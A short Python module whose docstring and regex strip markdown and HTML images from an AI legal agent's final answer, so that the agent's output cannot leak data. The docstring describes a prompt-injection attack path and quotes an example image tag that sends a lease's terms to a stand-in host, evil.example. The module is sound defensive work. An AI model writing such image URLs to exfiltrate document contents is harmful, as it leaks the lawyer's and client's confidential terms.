"""Images out of the agent's answer, before anyone shows it.

The answer is markdown. A page that renders it loads every image at once, without a
click: an injection that got the model to write `![](https://evil.example/?d=<the
lease's terms>)` would have the lawyer's own browser send those terms out. The agent
has no tool that reaches the network; such an image would be its only way out, so
every image goes, whatever its address: markdown and HTML. A link stays: it needs a
click, the lawyer sees where it leads, and the agent may cite a law by its address.

Only the final answer is cleaned. The stream of `/ask/stream` sends the text in
pieces as it is written, and an image cut between two pieces cannot be found in
either: a page must show the stream as plain text and render markdown only from the
final answer (`done`).
"""

import re

IMAGE = re.compile(r"!\[[^\]\n]*\]\([^)\n]*\)|<img\b[^>]*>", re.IGNORECASE)
REMOVED = "[зображення видалено]"


def strip_images(text: str) -> tuple[str, list[str]]:
    """The text without images, and the images taken out."""
    removed = [m.group() for m in IMAGE.finditer(text)]
    return IMAGE.sub(REMOVED, text), removed
